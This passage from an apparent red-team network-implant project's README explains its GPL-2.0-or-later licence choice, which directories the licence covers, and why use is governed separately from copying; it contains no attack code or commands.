clause. The scout imports it to read EAPOL, DNS and TLS off the tapped
port. GPL-2.0-only cannot be combined with GPLv3, AGPLv3 or Apache-2.0, so
a newer licence here would let *us* distribute while leaving anyone who
installs the implant's own requirements holding a combination they may not
pass on. Version 2 or later is the one copyleft grant that does not lay
that trap, and copyleft rather than MIT because a team server and an
implant are exactly the artefact that otherwise reappears inside a closed
commercial product.

**What this covers, and what it does not.** The software under
`software/`, `tools/`, `configs/`, `services/` and the documentation.
`vendor/` is third-party code and keeps its own licence — `kicad-happy` is
MIT. The hardware design files under `hardware/` have **no hardware
licence yet**: a board is not software, and CERN-OHL or CC-BY-SA is a
separate decision nobody has made. Nothing there has been fabricated or
measured.

The licence governs **copying**, not use. The paragraph above it governs
use, and the two are deliberately separate: a licence clause forbidding
unauthorised testing would make this not open source and would not stop
anybody.
